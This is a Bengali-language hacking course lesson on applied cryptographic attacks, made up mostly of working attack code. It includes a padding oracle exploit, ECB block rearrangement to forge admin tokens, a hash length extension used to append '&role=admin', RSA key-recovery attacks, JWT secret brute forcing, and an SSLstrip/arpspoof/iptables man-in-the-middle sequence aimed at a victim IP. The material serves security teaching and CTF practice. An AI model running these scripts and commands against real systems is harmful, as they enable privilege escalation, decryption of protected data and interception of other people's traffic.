# ক্লাস ২৫: Cryptography for Hackers — Applied Attacks 🔐

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** Math basics, Python, Web security

---

## 🎯 এই ক্লাসে যা শিখবেন

- Padding Oracle Attack
- ECB Mode Decryption Attack
- Length Extension Attack
- RSA Attacks (Small exponent, Wiener's)
- Hash collision ও MD5 attacks
- TLS/SSL misconfiguration attacks

---

## ১. Padding Oracle Attack

```python
#!/usr/bin/env python3
# padding_oracle.py — AES-CBC padding oracle exploit

import requests, base64

TARGET_URL = "https://vulnerable.com/decrypt"

def oracle(ciphertext_b64):
    """True if decryption succeeds (valid padding)"""
    r = requests.get(TARGET_URL, params={"ct": ciphertext_b64})
    return "error" not in r.text.lower() and r.status_code == 200

def padding_oracle_decrypt(ciphertext, iv):
    """CBC Padding Oracle → Plaintext decrypt করুন"""
    block_size = 16
    ciphertext_blocks = [ciphertext[i:i+block_size]
                         for i in range(0, len(ciphertext), block_size)]

    plaintext = b""
    prev_block = iv

    for block_num, block in enumerate(ciphertext_blocks):
        intermediate = bytearray(block_size)  # D(C) intermediate value

        for byte_pos in range(block_size - 1, -1, -1):
            padding_byte = block_size - byte_pos

            # Already found bytes set করুন:
            c_prime = bytearray(block_size)
            for k in range(byte_pos + 1, block_size):
                c_prime[k] = intermediate[k] ^ padding_byte

            # Brute force byte 0x00 - 0xFF:
            for guess in range(256):
                c_prime[byte_pos] = guess
                test_ct = base64.b64encode(bytes(c_prime) + block).decode()

                if oracle(test_ct):
                    # intermediate[byte_pos] = guess XOR padding_byte
                    intermediate[byte_pos] = guess ^ padding_byte
                    print(f"\r[+] Block {block_num}, Byte {byte_pos}: {chr(intermediate[byte_pos] ^ prev_block[byte_pos]) if 32 <= (intermediate[byte_pos] ^ prev_block[byte_pos]) < 127 else '.'}", end="")
                    break

        # Plaintext = IV XOR Intermediate:
        plain_block = bytes([intermediate[i] ^ prev_block[i] for i in range(block_size)])
        plaintext += plain_block
        prev_block = block

    # PKCS#7 padding remove করুন:
    pad = plaintext[-1]
    return plaintext[:-pad].decode(errors='replace')

# Real CT ও IV:
ciphertext = base64.b64decode("ENCRYPTED_DATA")
iv = base64.b64decode("IV_DATA")
print(padding_oracle_decrypt(ciphertext, iv))
```

---

## ২. AES-ECB Mode Attack

```python
#!/usr/bin/env python3
# ecb_attack.py — ECB Mode block manipulation

import base64, requests

# ECB Mode: same plaintext block → same ciphertext block!
# Attack: block rearrangement → user profile elevation

TARGET = "https://vulnerable.com/profile"

def request_token(email):
    r = requests.post(TARGET, data={"email": email})
    return base64.b64decode(r.text)

# -----------------------------------------------------
# Encrypted profile format (ECB encrypted):
# email=...(16)................|role=user(16).....|
# Block 1: "email=aaaaaaaaaa"  Block 2: "admin\x0b..."  Block 3: "role=user..."

# Step 1: admin block তৈরি করুন:
# "email=aaaaaaaaaa" = 16 bytes (exactly 1 block)
# তারপর "admin\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b\x0b" = 16 bytes (1 block)
admin_block_email = "a" * 10 + "admin" + "\x0b" * 11
admin_token = request_token(admin_block_email)
admin_block = admin_token[16:32]  # 2nd block = "admin" padded

# Step 2: role=user block কে replace করুন:
# "email=......" = aligned যেন role=user block টা separate block এ থাকে
# "email=" = 6 chars → 10 more chars = 16 bytes total
email_for_alignment = "a" * 13  # "email=" (6) + 13 = 19... adjust as needed
normal_token = request_token(email_for_alignment)

# role=user block (এটি replace করব):
crafted_token = normal_token[:32] + admin_block  # first 2 blocks + admin block

# Step 3: Send crafted token:
r = requests.get(TARGET + "/dashboard",
    cookies={"token": base64.b64encode(crafted_token).decode()})
print(r.text)  # admin access!
```

---

## ৩. Hash Length Extension Attack

```python
#!/usr/bin/env python3
# length_extension.py — SHA-1/MD5 length extension

# Vulnerability: MAC = Hash(secret || message)
# Attack: Hash(secret || message || padding || extension) এর valid MAC তৈরি!
# (secret জানা ছাড়া!)

# Tool: hashpump
# pip3 install hashpumpy

import hashpumpy, requests

# Known:
known_signature = "b94f6f125c79e3a5ffaa826f584c10d52ada669e"  # SHA-1
known_data = "username=alice&role=user"
secret_length = 16  # অনুমান

# Append:
append_data = "&role=admin"

# hashpump দিয়ে extended hash:
new_sig, new_data = hashpumpy.hashpump(
    known_signature,  # original signature
    known_data,       # original data
    append_data,      # data to append
    secret_length     # secret key length
)

print(f"New signature: {new_sig}")
print(f"New data: {new_data.hex()}")

# Send extended request:
r = requests.get("https://target.com/api",
    params={
        "data": new_data.hex(),
        "sig": new_sig
    })
print(r.text)  # hopefully admin!

# hashpump CLI:
# hashpump -s KNOWN_HASH -d KNOWN_DATA -a "&role=admin" -k SECRET_LENGTH
```

---

## ৪. RSA Attacks

```python
#!/usr/bin/env python3
# rsa_attacks.py

from math import gcd
from sympy import isprime, factorint
import gmpy2

# ─── Common Modulus Attack ─────────────────────────────────
# Same n, same message, different e → message recover!
def common_modulus(n, e1, e2, c1, c2):
    """Extended Euclidean: s1*e1 + s2*e2 = 1"""
    def extended_gcd(a, b):
        if b == 0: return a, 1, 0
        g, x, y = extended_gcd(b, a % b)
        return g, y, x - (a // b) * y

    g, s1, s2 = extended_gcd(e1, e2)
    if g != 1: return None

    # m = (c1^s1 * c2^s2) mod n
    if s1 < 0:
        c1 = gmpy2.invert(c1, n)
        s1 = -s1
    if s2 < 0:
        c2 = gmpy2.invert(c2, n)
        s2 = -s2

    m = pow(c1, s1, n) * pow(c2, s2, n) % n
    return m

# ─── Small Public Exponent (e=3) Attack ──────────────────
# যদি e=3 এবং m^3 < n → no modular reduction!
import gmpy2

def small_exponent_attack(n, e, c):
    """e=3: cube root of c"""
    m, exact = gmpy2.iroot(c, e)
    if m**e == c:
        return m  # exact cube root!
    return None

# ─── Wiener's Attack (small d) ────────────────────────────
def wieners_attack(n, e):
    """Small private exponent d → recover d via continued fractions"""
    from fractions import Fraction

    def continued_fraction(n, d):
        """Continued fraction expansion"""
        while d:
            yield n // d
            n, d = d, n % d

    def convergents(cf):
        """Convergents from continued fraction"""
        n0, n1 = 1, 0
        d0, d1 = 0, 1
        for q in cf:
            n0, n1 = q*n1 + n0, n1
            d0, d1 = q*d1 + d0, d1
            yield n1, d1

    for k, d in convergents(continued_fraction(e, n)):
        if k == 0: continue
        phi = (e*d - 1) // k
        # Check: n = p*q, phi = (p-1)(q-1)
        # p+q = n - phi + 1, check discriminant
        b = n - phi + 1
        disc = b*b - 4*n
        if disc > 0:
            sqrt_disc, exact = gmpy2.isqrt_rem(disc)
            if exact == 0:
                return d
    return None

# ─── RsaCtfTool ───────────────────────────────────────────
# github.com/RsaCtfTool/RsaCtfTool
# python3 RsaCtfTool.py --publickey key.pem --uncipherfile cipher.txt
```

---

## ৫. TLS/SSL Attack Testing

```bash
# ─── testssl.sh — comprehensive TLS testing ───────────────
# github.com/drwetter/testssl.sh
./testssl.sh https://target.com

# Check specific vulnerabilities:
./testssl.sh --full --jsonfile results.json https://target.com

# ─── Common TLS Vulnerabilities ──────────────────────────
# BEAST (CBC mode, TLS 1.0):
./testssl.sh --beast https://target.com

# POODLE (SSL 3.0):
./testssl.sh --poodle https://target.com

# HEARTBLEED (OpenSSL memory leak):
./testssl.sh --heartbleed https://target.com
nmap -sV --script ssl-heartbleed target.com

# LOGJAM (Weak DH — 512/768 bit):
./testssl.sh --logjam https://target.com

# Sweet32 (3DES):
./testssl.sh --sweet32 https://target.com

# ─── Certificate Issues ───────────────────────────────────
# Expired cert:
openssl s_client -connect target.com:443 | openssl x509 -noout -dates

# Self-signed / wrong CN:
openssl s_client -connect target.com:443 2>&1 | grep -i "verify"

# Weak signature (MD5/SHA1):
openssl s_client -connect target.com:443 2>&1 | openssl x509 -noout -text | grep "Signature Algorithm"

# ─── HSTS Bypass ─────────────────────────────────────────
# TLS stripping: SSLstrip
sslstrip -l 8080
arpspoof -i eth0 -t VICTIM_IP GATEWAY_IP
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
```

---

## ৬. Cryptographic Randomness Attacks

```python
# Predictable PRNG → Secret key prediction!

# PHP mt_rand() exploit:
# mt_rand() দিয়ে token generate করা → crack করুন!
# php_mt_seed tool:
# sudo apt install php-mt-seed
# php_mt_seed TOKEN  # → mt_srand() seed খুঁজবে

# Python random (Mersenne Twister) prediction:
# যদি 624 consecutive outputs জানা থাকে:
from randcrack import RandCrack
rc = RandCrack()

# 624x 32-bit outputs collect করুন:
for i in range(624):
    rc.submit(known_output[i])

# এখন predict করুন:
next_val = rc.predict_randint(0, 100)

# ─── JWT with Weak Secret Attack ─────────────────────────
# (Class 12 এর continuation)
import jwt

# Decode without verification (সব claims দেখুন):
decoded = jwt.decode(token, options={"verify_signature": False})
print(decoded)

# Brute force:
for secret in open("wordlist.txt"):
    try:
        jwt.decode(token, secret.strip(), algorithms=["HS256"])
        print(f"[+] Secret: {secret.strip()}")
        break
    except: pass
```

---

## ✅ চেকলিস্ট

- [ ] Padding Oracle attack বুঝি ও Python এ implement করেছি
- [ ] ECB block rearrangement attack করেছি
- [ ] hashpump দিয়ে length extension করেছি
- [ ] RSA common modulus attack concept জানি
- [ ] testssl.sh দিয়ে TLS scan করেছি
- [ ] Heartbleed test করেছি
- [ ] Random seed crack tool ব্যবহার করেছি
- [ ] CryptoHack.org challenges করেছি

---

[⬅️ Class 24: Threat Intelligence](class-24.md) | [🏠 হোম](README.md) | [➡️ Class 26: Fuzzing ও Zero-Day](class-26.md)
